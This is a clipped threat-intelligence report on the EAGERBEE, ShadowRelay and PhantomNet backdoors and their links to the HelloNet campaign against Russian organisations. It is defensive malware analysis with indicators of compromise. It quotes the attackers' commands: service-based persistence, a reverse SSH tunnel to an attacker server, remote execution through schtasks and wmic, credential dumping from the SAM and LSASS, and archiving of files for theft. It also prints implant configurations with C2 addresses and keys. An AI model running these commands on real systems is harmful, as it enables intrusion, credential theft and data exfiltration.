---
title: "From EAGERBEE to PhantomNet 2026: tracing the links between backdoors and the HelloNet campaign in attacks on Russia"
source: https://securelist.com/eagerbee-phantomnet-2026-backdoors-hellonet/122145/
source_host: securelist.com
clip_date: 2026-12-06T06:04:36+08:00
trace_id: 6465c6be-1e6d-4486-91b6-9c90fddd9de5
content_hash: c3cd852a3afe8bc03bf3a208d3d4e4b52415821afd8056db8169959319c5bd78
status: synced
tags: []
series: null
feed_source: Kaspersky Securelist
ai_summary: null
ai_summary_style: null
images_status:
  total: 17
  succeeded: 17
  failed_urls: []
notion_page_id: 42d75244-d011-81d6-a579-fe210ff2dd98
ioc:
  cves: []
  cwes: []
  hashes:
    - 05f52c204d17e8e77c49307b20ed51f0
    - 1bfe2b9493128574907a8279256a8bcc
    - 24425b8093a62f0dd6146433c1512da8
    - 3fc2e5595db5fd940064055400ba0b89
    - 43f77c670bd24663463f169a533d749c
    - 49d010bce681df8d560184e5aaa3cfe2
    - 6001829a128fe264b4403138700c11a8
    - 6a63d036581e091260e959f2821a7baf
    - 8ebef026edb03188c032074521584f67
    - 9466aa6a33ee07d0b3cb4189d439a3ca
    - a435b2a7b224fa96a614a12350200d59
    - a73f0fa21e7f895d6182aaa0290d889e
    - c12f657efa3fa47e43e2b313a4e28d27
    - ced9a1d9f49704d4fbc9a3b03d8610a1
    - d7078d00009d85cc42aa367635d4ddc4
    - e2a4fa22e28b65aa5abcaf6ddcb10623
  domains: []
  tools: []
  techniques: []
---

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/17d9d493f9962c94.jpg)

## Introduction

Our research began with monitoring the activity of EAGERBEE (also known as Donnect, Thumtais, and HDMan), a modular backdoor that several Chinese-speaking groups, including CoughingDown, Worok, and Obstinate Mogwai, use for cyber-espionage. While analyzing telemetry from dozens of infected hosts in Russia and Belarus, we discovered a previously undocumented EAGERBEE plugin that supports more than 50 commands.

Further research showed that in about a third of cases, the attackers deployed the ShadowRelay modular implant alongside EAGERBEE. ShadowRelay, in turn, turned out to be linked to the [HelloNet APT campaign](https://securelist.com/tr/hellonet-vipnet/120700/), which we documented earlier. In that campaign, the attackers used a previously unknown toolset launched through the ViPNet update system.

As we continued to study HelloNet activity, we found that the campaign used a new version of the PhantomNet modular backdoor (also known as SManager, DOWNTOWN, and CoughingDown Core Module). The attackers used it to install EAGERBEE and ShadowRelay.

Key findings from our research:

-   Discovery of HiveMind, a new EAGERBEE plugin that supports several dozen commands and has been used in attacks since at least July 2024.
-   Confirmation that EAGERBEE attacks on Russian organizations began before the backdoor was first publicly reported, and that the version used in these attacks evolved in parallel with the versions seen in campaigns that hit other countries.
-   Identification of two previously undocumented ShadowRelay plugins: a shell plugin and a file plugin.
-   Previously unknown links established between EAGERBEE, ShadowRelay, PhantomNet, and the HelloNet campaign.
-   Reconstruction of the attackers’ post-exploitation activity that relied on the ShadowRelay, HelloBackdoor, and PhantomNet backdoors.
-   Discovery of a new loader, Typhoon Loader.
-   Analysis of the history of PhantomNet’s development, naming, and attribution.
-   Examination of the new version of PhantomNet and its components: the WasmLoader and the updated ExplorerManager and RemoteShell plugins.

This report follows the timeline of our investigation. We start with EAGERBEE activity and its new plugin (Phase 1), then move on to the accompanying ShadowRelay implant (Phase 2), trace their overlaps with the HelloNet campaign (Phase 3), and finally take a detailed look at the new version of the PhantomNet backdoor (Phase 4).

## Phase 1. EAGERBEE activity and a new plugin

During our daily threat hunting, we found several dozen hosts in Russia and Belarus infected with EAGERBEE. The initial infection vector remains unknown. The attackers placed EAGERBEE in the following paths and registered it as a service:

|     |     |     |
| --- | --- | --- |
| **DLL path** | **Service name** | **Service start command** |
| С:\\Windows\\System32\\zomnet.dll | Ntmssvc | C:\\Windows\\System32\\svchost.exe -k netsvcs |
| C:\\Windows\\System32\\imsman.dll | Irmon |

The file `C:\Windows\System32\imsman.dll` (internal module name: `zmm_tls_dll_v3.dll`) was compiled on May 8, 2023, at 03:29:39 UTC. It appeared on the infected hosts in November 2025 and used the *top.argshipgis\[.\]com* domain as its C2 server. The library exports the ServiceMain function and is protected with VMProtect, which obfuscates WinAPI calls (without function virtualization) and the control flow. SOLAR 4RAYS researchers [described](https://rt-solar.ru/solar-4rays/blog/5544/) this persistence method and the module name (`zmm_tls*`) back in May 2025. This version of EAGERBEE contains only minor changes.

A closer analysis of the telemetry showed that the attackers had used EAGERBEE to launch a previously unknown plugin, which we named EAGERBEE HiveMind.

### EAGERBEE HiveMind plugin

We found the new HiveMind DLL plugin in the memory of the `C:\Windows\System32\svchost.exe -k netsvcs -s` Irmon process. The module name is puredllHM2x64.dll, and its build timestamp is April 26, 2022, 02:33:18 UTC. It had no VMProtect protection or control flow obfuscation.

The plugin is a DLL that exports the b and `Transfile` functions. The b function takes two arguments, which initialize two global variables that the main code does not use. The plugin’s main code is in the `Transfile` function, which also takes two arguments:

1.  The data buffer received from the EAGERBEE C2 server
2.  The length of this buffer

The `Transfile` function implements a full-featured, previously undocumented backdoor that supports more than 50 commands, most of which have three or four subcommands each.

#### Plugin interaction process

The EAGERBEE implant downloads the plugin from the C2 and processes it in the same way [our fellow security researchers described earlier](https://rt-solar.ru/solar-4rays/blog/5544/):

1.  The plugin is transmitted over TLS, and the plugin body itself is additionally encrypted.
2.  Decryption uses the following XOR-based algorithm:  
    
    ```python
    def transform_bytes(data: bytes) -> bytes:
        result = bytearray(len(data))
        for i, b in enumerate(data):
            result[i] = ((b ^ 0xB2) - (i % 100)) & 0xFF
        return bytes(result)
    ```
    
3.  Decompression uses zlib.

Once decrypted, the plugin is reflectively loaded into memory, and its entry point is invoked. To do this, EAGERBEE uses the `MemoryLoadLibrary` function from the open-source [MemoryModule](https://github.com/fancycode/MemoryModule/) project. The implant then gets the address of the `Transfile` exported function through `MemoryGetProcAddress` and starts the interaction process shown below.

[![How EAGERBEE works with the plugin](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/f85bda2c3c0449ee.png "eagerbee-phantomnet1")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02162820/eagerbee-phantomnet1.png)

How EAGERBEE works with the plugin

First, EAGERBEE prepares the following structure:

```
struct zmm_API {
   QWORD func1_zmm_deflate_enc_and_c2_send;
   QWORD func2_zmm_c2_recv_data;
   QWORD func3_zmm_dtor;
   QWORD func4_zmm_ctor;
   QWORD func5_ret_0;
   QWORD gap;
   QWORD zmm_object; // main EAGERBEE object used for C2 connection
}
```

It then calls the plugin’s `Transfile` function, passing a pointer to this structure as the first argument and a special length value of `-2 (0xFFFFFFFE)` as the second. When this value is processed, the plugin is initialized and information about the system is sent to the C2. The EAGERBEE implant then enters a command-processing loop, which ends when it receives a zero-length command.

#### EAGERBEE HiveMind plugin commands

The plugin supports 49 main commands: 0, 1, 2, 3, 4, 12, 13, 14, 16, 17, 18, 19, 20, 21, 22, 24, 25, 26, 27, 28, 29, 30, 34, 35, 36, 37, 38, 40, 41, 42, 43, 44, 45, 46, 506, 507, 508, 509, 510, 511, 512, 513, 514, 515, 516, 517, 518, 519, 520 – or 52 in total if you count the three auxiliary commands.

The most notable main commands are:

-   Lateral movement (513, 514, 520): remote code execution on other hosts through WMI and Task Scheduler (with COM API functions), the legacy AT mechanism (513, 514), and a one-time service (520, which is created through direct RPC calls). Commands 513/514 also support their own subcommands: `upf` (uploading files to a remote host) and `df` (downloading).
-   45: collecting certificate information (subject name, friendly name) from the MY, CA, ROOT, and SPC (Software Publisher Certificate) stores.
-   28: a mini-shell with its own commands for navigating the file system and loading DLLs `(cd, cfc, ld, fd, dd)`. All other commands are executed through CreateProcessW, and the process itself terminates after 24 minutes (the timeout is configurable).
-   3: covert, slow exfiltration with delays; if access is denied, raw data is read from disk clusters into the `%TEMP%\~raXXXX.tmp` file (the file is not deleted).
-   34: library and process operations: enumerating processes by PID with usernames, modules and threads; dropping/deleting DLLs on the file system; reflectively loading libraries from the C2 server and injecting them into the Power service process `(svchost.exe)` through `VirtualAllocEx + WriteProcessMemory`, then calling the `ReflectiveLoader` function through `CreateRemoteThread`.
-   507/508: a hidden interactive `cmd.exe` shell launched with the `explorer.exe` token.
-   516: an ephemeral DLL (2MB max, only one at a time) that is loaded into memory and unloaded after N minutes.
-   518: downloading and managing an additional plugin (up to 1MB, no more than one at a time).
-   519: a SOCKS proxy that relays traffic between the C2 server and the target host through the compromised system.
-   12: running a malicious payload with the `cmd.exe` token: the payload is saved to `%TEMP%\z`, executed, and deleted after 2 seconds, after which the %PUBLIC%\\u file is sent to the C2 server and also deleted.

The remaining commands (0–2, 4, 13–27, 29–33, 35–44, 46, 506, 509–515, 517) handle standard operations: reconnaissance (collecting data on the system, services, registry, network, devices, software, and windows), file operations (searching, deleting, copying, renaming, timestomping, and creating password-protected CAB archives), downloading files from a URL or the C2 server, and power management (42).  
Three auxiliary plugin management commands:

| **Command** | **Description** |
| --- | --- |
| \-3 (0xFFFFFFFD) | Terminate |
| \-2 (0xFFFFFFFE) | Initialize the plugin and send system information (through command 506) |
| \-1 (0xFFFFFFFF) | Not implemented |

#### Regional differences in EAGERBEE implementations

In January 2025, we published [research on EAGERBEE attacks in the Middle East](https://securelist.com/eagerbee-backdoor/115175/), where we provided the first description of the plugins used in those attacks. The new EAGERBEE HiveMind plugin differs significantly from those plugins in both its code and its architecture:

|     |     |
| --- | --- |
| **EAGERBEE in attacks on the Middle East** | **EAGERBEE in attacks on Russia** |
| **Downloading and running plugins** |     |
| To load a plugin, the server sends a string followed by a payload known as Plugin Orchestrator.  <br>If the received string matches a value hardcoded in the backdoor and unique to each sample, EAGERBEE gets the address of the first exported function in Plugin Orchestrator and calls that. | To load a plugin, the server sends it encrypted with a custom XOR algorithm and compressed with zlib.  <br>The backdoor uses the MemoryModule project to load the plugin into memory and get the address of the Transfile exported function. It then uses the Transfile function to initialize the plugin and send commands to it. |
| **Plugin architecture** |     |
| A compact orchestrator plugin that loads other specialized plugins (File Manager, Process Manager, Service Manager, Remote Access Manager, and Network Manager) | A single monolithic plugin that implements a large number of diverse functions and can load additional modules when needed |

The figure below shows the differences between the exported functions of EAGERBEE HiveMind and Plugin Orchestrator.

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/06551bf48b8ca705.jpg "exports_eagerbee EN3")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02223058/exports_eagerbee-EN3.jpg)

Comparison of exported functions in EAGERBEE plugins

It is also worth noting that although the first reports of EAGERBEE attacks on Russia were only published in [late 2024](https://rt-solar.ru/solar-4rays/blog/4753/) and [May 2025](https://rt-solar.ru/solar-4rays/blog/5544/), the earliest known EAGERBEE sample `(MD5: C12F657EFA3FA47E43E2B313A4E28D27)` was deployed by the attackers as early as April 2022 – and it already contained code for the Transfile function. For comparison: the [first public study of EAGERBEE](https://www.elastic.co/security-labs/threat-command/introducing-the-ref5961-intrusion-set) by Elastic tentatively dates the earliest evidence of activity linked to this backdoor to September 2022. The evidence is related to a targeted campaign against Mongolia that used the Middle Eastern variant, with no mention of the Transfile function.

This timeline confirms that the attacks on Russia began before EAGERBEE was first publicly reported, and that the backdoor version used in these attacks evolved in parallel with the versions used in the campaigns abroad. Our telemetry shows that the EAGERBEE HiveMind plugin has been used in attacks on Russian organizations since at least July 2024 and is still in use today – the attackers continue to actively use and improve this tool.

A detailed analysis of telemetry from EAGERBEE-infected hosts also showed that in about a third of cases, another modular implant was deployed alongside EAGERBEE: ShadowRelay, which Solar 4RAYS researchers [described](https://rt-solar.ru/solar-4rays/blog/6328/) in January 2026.

## Phase 2. ShadowRelay implant and its plugins

ShadowRelay supports additional plugin loading, client and server modes, process injection, and network port reuse. It can also set up communication between infected nodes, including those without direct internet access. Although ShadowRelay was discovered during a period of Obstinate Mogwai activity, the researchers could not definitively link the tool to any known group.

While analyzing the available telemetry, we found that a separate loader was used to launch ShadowRelay in July 2025.

### ShadowRelay loader

The loader ran on the infected system as a service named `AppMgmt`. Its main purpose is to keep ShadowRelay running uninterrupted.

When launched, it enumerates all running processes and checks whether `CryptoAxw.exe` is among them. If the process is not found, the loader launches a new ShadowRelay instance with the following command:

```
C:\ProgramData\Taxcom\CryptoAxw.exe 078735a8a5c0543205e4
```

The extracted configuration of this implant is shown below.

```json
{
   "mode": "client",
   "proto": "tcp",
   "svri": "5.39.253[.]206",
   "svrp": 443,
   "reconnintv": 456,
   "enctype": "aes",
   "aeskey": "]zf,.Hso'!x3|ezz/hzHzxa(P=x.bB.r",
   "rsapubkey": "not set",
   "rsaprikey": "not set",
   "antidebug": 1,
   "autodelete": 0,
   "autostart": 0,
   "portreuse": 0,
   "envpara": "4ce23b0debcf75d43f53",
   "targetprocess": "",
   "usehttp": 0,
   "servicename": "svcsvc",
   "servicedesc": "OneDrive client application",
   "beattimeout": 58
}
```

### ShadowRelay plugins

As noted above, ShadowRelay is a modular backdoor, but no information about its plugins has been openly published until now. During our research, we found two plugins that run directly in memory.

### ShadowRelay shell plugin

All ShadowRelay plugins must share the same architecture and export three functions:

-   `plugin_init`: initialization
-   `plugin_deinit`: deinitialization
-   `plugin_task`: control interface

On initialization, the shell plugin creates three channels to handle C2 commands sent through ShadowRelay. By default, all channels use cmd.exe to execute commands, but the plugin also supports several shell types: `cmd, ftp, telnet, PowerShell, Python`, and `SSH`.

The plugin communicates with the shell process through pipes, so the shell process keeps running and can continuously execute incoming commands.  
Commands for this plugin have a simple structure:

```
<1-byte channel number><command string>
```

If the command string starts with the name (in lowercase) of a supported shell type, the plugin launches a new shell of that type for the selected channel. There is also a special `##RRSET` command that terminates the plugin.

### ShadowRelay file plugin

This plugin mainly gives the attackers tools for working with files. It uses the following command structure:

```
<2-byte command ID as a string><JSON with command arguments>
```

The table below lists all commands that the file plugin supports.

|     |     |
| --- | --- |
| **Command ID** | **Description** |
| 2   | Returns a directory’s contents and a list of available logical drives. Interestingly, the developers made a typo in the JSON, naming the logical drive list field “drivers” instead of “drives”. |
| 3   | Downloads a file from the C2 server. The command supports chunked file transfer. In addition, if the offset argument is non-zero, the plugin can append data to the file instead of overwriting it entirely. |
| 4 or 5 | Uploads a file or directory to the C2 server. |
| 6   | Renames a file. |
| 7   | Deletes a file. |
| 8   | Runs a file. |

The command with ID 4 or 5 (two commands were probably merged) uploads a file or directory to the C2 server. If the C2 server requests a directory on the target system, the file plugin packs all of its contents into a `.tar` archive. It saves the archive to `C:\Windows\Temp\<random>.tar`, where `<random>` is a random 10-byte alphanumeric string.

There is one limitation: if the target directory contains more than 100 files, the command fails.

To run files (command 8), the plugin uses a temporary `.bat` file. Once it has the path to the target file, the plugin creates a script at `C:\Windows\Temp\<random>.bat`, where the `<random>` string is generated the same way as when the `.tar` archive is created.

This script contains the following code:

```
@echo off
chcp 65001
start "" /B "<path to target file>"
del %%0
```

The `.bat` file is then executed through `WinExec` with the command `cmd /c call <path to .bat file>`.

## Phase 3. New links between backdoors and the overlap with the HelloNet campaign

A closer look at telemetry from the infected hosts revealed new links between the implants described above and the HelloNet campaign. We also found a new version of the PhantomNet backdoor.

### Links between ShadowRelay, EAGERBEE, and the HelloNet campaign

We found a ShadowRelay backdoor sample (MD5: 9466AA6A33EE07D0B3CB4189D439A3CA) that was used from January through May 2026 and had the following configuration:

```json
{
"mode": "client",
"proto": "tcp",
"svri": "5.39.253[.]206",
"svrp": 443,
"reconnintv": 456,
"enctype": "aes",
"aeskey": "]zf,.Hso'!x3|ezz/hzHzxa(P=x.bB.r",
"rsapubkey": "not set",
"rsaprikey": "not set",
"antidebug": 1,
"autodelete": 0,
"autostart": 0,
"portreuse": 0,
"envpara": "4ce23b0debcf75d43f53",
"targetprocess": "",
"usehttp": 0,
"servicename": "svcsvc",
"servicedesc": "OneDrive client application",
"beattimeout": 58
}
```

The backdoor was located at the following paths:

```
C:\ProgramData\Microsoft\ServerManager\EventMt.exe
C:\ProgramData\Microsoft\Search\EventMg.exe
```

The C2 server specified in the configuration, 5.39.253\[.\]206, had already appeared in our earlier investigation of the HelloNet campaign – back then, it was used to create a reverse SSH tunnel to the compromised infrastructure.

In addition, in May 2026, we found that during a remote access session through ShadowRelay, the attackers had placed an EAGERBEE implant on the compromised system at `C:\Windows\System32\zomnet.dll` (MD5: D7078D00009D85CC42AA367635D4DDC4) and registered it as a service with the following commands:

```dockerfile
sc create Ntmssvc binpath= "C:\Windows\System32\svchost.exe -k netsvcs" type= share start= auto displayname= "Network Monitor Serial Service"
sc description Ntmssvc "Retrieves the serial number of any portable music player connected to your computer."
sc failure Ntmssvc reset= 0 actions= restart/0
reg add HKLM\SYSTEM\CurrentControlSet\Services\Ntmssvc\Parameters /v ServiceDll /t REG_EXPAND_SZ /d C:\Windows\System32\zomnet.dll
reg add HKLM\SYSTEM\CurrentControlSet\Services\Ntmssvc\Parameters /v ServiceMain /t REG_SZ /d ServiceMain
reg add HKLM\SYSTEM\CurrentControlSet\Services\Ntmssvc\Parameters /v ServiceDllUnloadOnStop /t REG_DWORD /d 1
```

These findings allow us to link the ShadowRelay backdoor to the EAGERBEE implant and the HelloNet campaign.

#### Post-exploitation activity through ShadowRelay

Besides the commands above, used to install EAGERBEE as a service, we identified other commands that the attackers ran after gaining persistence in the infrastructure. We grouped all the commands we found into categories.

#### Reconnaissance

```html
net use
net user <username> /do
ping <domain name> -n 1
tasklist
ping -w 1 -n 1 <ip> | findstr "TTL="
net group <group name> /do
netstat -ano >>$temp\tmp.ini
psping.exe -accepteula <ip>
iplircmd.exe /I <node id>
```

Along with standard commands, the attackers used `iplircmd.exe`, an internal ViPNet tool for getting information about network nodes.

#### Tunneling

To access the compromised network through their own server, the attackers set up reverse SSH tunnels with a renamed plink client from the PuTTY suite. The executable was disguised under different names on different hosts:

-   anythink.exe;
-   mozproxy.exe;
-   frontpage.exe;
-   psagent.exe;
-   chromeupdate.exe;
-   pagent.exe.

The attackers mostly used ports associated with common services, such as 3389, 8291, 443, and 80. The command for setting up a reverse SSH tunnel had the following format:

`<renamed plink> -C -N -R 8291:<local_ip>:8291 <username>@107.148.37[.]48 -P 58311 -pw <password>`

#### Lateral movement

The attackers tried to remotely launch new ShadowRelay samples on other machines. The command for launching ShadowRelay had the following format:

```
<executable name> <random 20-character hexadecimal parameter>
```

As with the plink executables, the attackers gave ShadowRelay various names to disguise it as legitimate services and system components. Examples of detected file names:

-   SblUpdate64.exe;
-   EventMD.exe;
-   EventMg.exe;
-   Conexant.exe;
-   CryptoAxw.exe.

Remote execution commands on neighboring hosts:

```html
net use \\<ip> <password> /user:<username>
schtasks /Create /S <ip> /U <username> /P <password> /SC ONCE /ST 19:00 /TN docker /TR <cmd> /RU system
schtasks /run /S <ip> /U <username> /P <password> /TN docker
wmic /node:<ip> /user:<username> /password:<password> process call create <cmd>
wmic RDTOGGLE WHERE ServerName=<domain name> call SetAllowTSConnections 1
```

#### Credential extraction

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1 /f
reg save hklm\sam sabg.log
proc.exe -ma 1140 -accepteula c:\windows\tasks\1.dmp
```

(In the last command, `proc.exe` is a renamed ProcDump utility used to dump process memory).

#### File theft

On one of the compromised systems, we found that the attackers had tried to steal documentation for specialized Russian software.

```html
C:\progra~1\winrar\rar.exe a -r -inul -m5 -hp<password> c:\users\<username>\tmp.dat z:\<software name>*.doc z:\<software name>*.xls z:\<software name>*.vsd* z:\<software name>*.pdf
```

### PhantomNet’s links to EAGERBEE, ShadowRelay, and the HelloNet campaign

While investigating ShadowRelay activity, we also found that during the HelloNet campaign, the attackers deployed PhantomNet, a long-known modular backdoor, in memory. Since 2017, several Chinese-speaking groups, including Worok, CoughingDown, and IronHusky (TA428), have used it in targeted attacks on organizations across various industries. Below, we use two compromised hosts as examples to examine how PhantomNet was used and what the attackers did after exploitation.

#### Post-exploitation activity through HelloBackdoor

On both infected hosts, the attackers placed two components:

-   -   HelloInjector (*C:\\Program Files (x86)\\InfoTeCS\\VIPNet Update System\\wtsapi32.dll*)

-   -   HelloBackdoor (*C:\\Program Files (x86)\\InfoTeCS\\ViPNet CSP\\Rngsdkcfg.Exe*)

Shortly afterward, they launched HelloBackdoor, (*C:\\Program Files (x86)\\InfoTeCS\\ViPNet CSP\\Rngsdkcfg.Exe*, *MD5: 1BFE2B9493128574907A8279256A8BCC*), on the system, which the attackers used to execute all further actions.

#### First incident

Some of this activity was mentioned in our [post](https://securelist.com/tr/hellonet-vipnet/120700/) on the HelloNet campaign (see the “Detected TTPs” section). Below is a more detailed breakdown with comments.

In late May, the attackers ran the following commands through HelloBackdoor:

Reconnaissance commands:

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/a6c2ad9fd01fff95.png "eagerbee-phantomnet3")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02165337/eagerbee-phantomnet3.png)

Search for ViPNet key distribution packages:

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/624c5a874b8bb36c.png "eagerbee-phantomnet4")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02165351/eagerbee-phantomnet4.png)

The attackers then copied the required files to the victim’s host and used `puh.exe` (MD5: 6001829A128FE264B4403138700C11A8) to add the `autoit3.exe` interpreter to the exclusion list of ViPNet Application Control, the component that monitors and controls the network activity of applications:

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/a4194e1f693a8e1f.png "eagerbee-phantomnet5")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02165414/eagerbee-phantomnet5.png)

The `puh.exe` utility is written in C++ and contains the following help text in its strings:

```
Usage: %s [add|del] path [white|black]
```

To add a file to the exclusions, it uses undocumented COM API calls to ViPNet components. Similar functionality was seen as early as in the [2021 attacks through ViPNet](https://rt-solar.ru/solar-4rays/blog/5487/), but at that time, the attackers sent IOCTL codes to the `ITCSRF.sys` driver. This shows that the attackers continue to study ViPNet software in depth and keep finding new ways to achieve their goals.

Next, the attackers launched the PhantomNet backdoor:

We don’t know the contents of `C:\Windows\data.dat`, but our telemetry recorded the PhantomNet backdoor in memory, as well as the files `path` and `SysConfig.dat` appearing in the `%ALLUSERSPROFILE%` directory around the time the command was executed. Based on these signs, we can assume with high confidence that the command was used to launch PhantomNet.

Later, the attackers ran `pagent.exe` (a renamed plink utility) several times to set up a reverse SSH tunnel:

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/d0e276a025ff649f.png "eagerbee-phantomnet7")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02165727/eagerbee-phantomnet7.png)

The attackers targeted IP addresses in the ViPNet virtual address space, with 443 as the destination port.

#### Second incident

In the second infrastructure, we found that the attackers’ activity also began with HelloBackdoor. The full timeline of their actions is shown in the figure below:

[![Attacker activity in the second incident](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/678d5fb6bff4cd59.png "eagerbee-phantomnet8")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02165750/eagerbee-phantomnet8.png)

Attacker activity in the second incident

In late May 2026, the attackers used HelloBackdoor to download and launch the PhantomNet backdoor. Two days later, the RemoteShell plugin was used to upload a BAT script to the host: `C:\Windows\InstallRU.cmd`.

The next day, as in the examples above, the attackers began running a renamed copy of the legitimate plink client (under the name `pagent.exe`) to set up a reverse SSH tunnel. They tried to reach TCP port 443 on internal hosts in the compromised infrastructure through the same server used in the first incident.

In early June 2026, the attackers launched an unknown malware, `vmtools.exe` (MD5: 05F52C204D17E8E77C49307B20ED51F0):

```
C:\Windows\cursors\vmtools.exe --dat_file ig.tp --dat_key "Pd+RYq9ke3falXU6fxr9dfLHre1Ngtms"
```

(The contents of the files could not be determined).

In mid-June 2026, the attackers deployed a previously undocumented loader, `tsvipsrv.dll (MD5: 6A63D036581E091260E959F2821A7BAF)`, which we named Typhoon Loader – more on this in the next section.

In early July 2026, they installed ShadowRelay, protected with VMProtect, at `C:\Program Files\Sobol\SblUpdate64.exe`.

Two days later, the attackers used the PhantomNet RemoteShell plugin to launch the previously deployed ShadowRelay with the following command:

```
wmic process call create "cmd /c c:\progra~1\sobol\SblUpdate64.exe 0087aefedb61f3a53b2c"
```

#### Typhoon Loader

Typhoon Loader is **protected with VMProtect and** designed to fetch shellcode from a C2 server. It reflectively loads its own image through the `EnumSystemGeoID` callback function. On subsequent runs, it reads its configuration from `C:\Windows\Fonts\HOTTOWER.TTF`: the port, the IP address `176.32.39[.]195`, and API function hashes calculated with a modified djb2 algorithm.

[![Modified djb2 algorithm](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/981075f6c546e7b4.png "eagerbee-phantomnet9")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02170114/eagerbee-phantomnet9.png)

Modified djb2 algorithm

The loader connects to the C2 server over a custom binary protocol on top of raw TCP. Instead of ws2_32 functions, it makes direct low-level `NtDeviceIoControlFile` calls with the AFD_RECV and AFD_SEND IOCTL codes.

[![Message to the C2 server](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0724f68fa9699cec.png "eagerbee-phantomnet10")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02170203/eagerbee-phantomnet10.png)

Message to the C2 server

If the connection fails, it keeps retrying in an infinite loop.

#### Timeline of PhantomNet development, names, and attribution

Before we look at the new features of the PhantomNet backdoor, let us trace the history of its names and attribution in the diagram below.

[![Timeline of PhantomNet backdoor development and attribution](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/53ca5c70f9e99db3.png "eagerbee-phantomnet11")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02170243/eagerbee-phantomnet11.png)

Timeline of PhantomNet backdoor development and attribution

Public research on PhantomNet activity appears above the timeline. Below it, in the dotted box, are our own private reports, available to customers of the Kaspersky Threat Intelligence Reporting service. To learn more, contact us at [intelreports@kaspersky.com](mailto:intelreports@kaspersky.com).

According to [research by NTT Security](https://jp.security.ntt/insights_resources/tech_blog/102glv5), the earliest PhantomNet samples were uploaded to VirusTotal as far back as March 2017, and a new version named SManager appeared in December 2020. The name was expected to stick for later versions of this modular backdoor. However, that same December, ESET researchers published [a report](https://www.welivesecurity.com/2020/12/17/operation-signsight-supply-chain-attack-southeast-asia/) on a supply chain attack in Vietnam. They chose to use the original name, PhantomNet, because it had appeared in earlier versions of the malware.

In October 2023, Elastic researchers published a [report](https://www.elastic.co/security-labs/introducing-the-ref5961-intrusion-set) on the REF5961 group’s activity and the EAGERBEE backdoor. During their analysis, they also identified the DOWNTOWN modular implant and noted its technical similarities to SManager/PhantomNet, particularly in its plugin architecture and in how certain functions were built.

Later, in June 2024, Sophos researchers investigating [Operation Crimson Palace](https://www.sophos.com/en-us/blog/operation-crimson-palace-a-technical-deep-dive) reported that PhantomNet had been used in attacks on a government organization in Southeast Asia. The report also explicitly mentioned its alternative names: SManager and DOWNTOWN.

In January 2025, we published [research](https://securelist.com/eagerbee-backdoor/115175/) on EAGERBEE attacks against organizations in the Middle East. In addition to EAGERBEE, we found a modular backdoor there that we track as Core Module, which belongs to the PhantomNet/SManager family. We have historically linked it to the Chinese-speaking group CoughingDown.

In the same publication, we presented additional evidence of a possible link between EAGERBEE and CoughingDown:

-   Both backdoors were launched through Windows services created on the same day with the same web shell.
-   One of the Core Module C2 servers had previously been reported by other researchers as an EAGERBEE command-and-control server.

Below, we take a closer look at the CoughingDown group itself, for two reasons: very little is publicly known about it, and PhantomNet is one of its main tools.

We first used the name CoughingDown in our 2020 reports, where we noted the group’s strong similarities to Higaisa and Ghost Dragon. In November 2020, we described a modular framework built around Core Module. In a 2021 report, we showed that Core Module was related to PhantomNet, which had been used in a supply chain attack in Vietnam, and pointed out its connection to LuckyMouse. In a September 2024 report, we described a new version of PhantomNet. The backdoor had expanded its reach beyond Asia to dozens of countries across the world, including Brazil and European countries.

We also found a debug string containing the project directory path in WasmLoader, the loader for the new PhantomNet version, which we describe in more detail below. It suggests that the developers still call the backdoor SManager internally.

```
J:\Project\project\DA\New Rat 2025-07-03 35\
SManger2025\code\WasmLoader\wasm3.m3_compile.c
```

In the updated RemoteShell plugin, a component of the new PhantomNet version that we also cover below, we found similar strings revealing the project directory path, where the developers use the internal name LZ RAT for PhantomNet.

```
J:\Project\project\DA\2025 LZ RAT 20\
Code2025_LZ_2\code\plugins\pluginS\RemoteShellS\shared\BackgroundDesktop.cc
```

To avoid complicating an already confusing naming history, we decided to keep calling the backdoor PhantomNet.  
To sum up, here are the key facts about the PhantomNet backdoor:

-   It has been used by several Chinese-speaking groups since 2017.
-   It most often appears in public research as PhantomNet, but is also known by other names (SManager, DOWNTOWN, Core Module).
-   It is one of the main tools used by the Chinese-speaking group CoughingDown.

We also use the name PhantomNet for the new version of the modular backdoor discovered in 2026. In the following sections, we show that this implant evolved from the 2020 and 2024 versions of Core Module.

## Phase 4. New version of PhantomNet backdoor

Above, we described how attackers used HelloBackdoor to launch the new version of PhantomNet. Next, we look at the main capabilities of the updated PhantomNet backdoor and compare it with the 2020 Core Module and the 2024 PhantomNet.

The PhantomNet backdoor now has a much larger file system footprint. Previously, it existed either as a [DLL file](https://securelist.com/eagerbee-backdoor/115175/) or, according to our 2024 private report, in encrypted form in the registry. In the 2026 version, PhantomNet components are placed in the file system as follows:

|     |     |
| --- | --- |
| **Path** | **Description** |
| %PUBLIC%\\Libraries\\data.dat | Encrypted shellcode and PhantomNet backdoor |
| %PUBLIC%\\Libraries\\mscoree.dll | WasmLoader (described below) |
| C:\\ProgramData\\path | XOR-encrypted original path of the PhantomNet installation files |
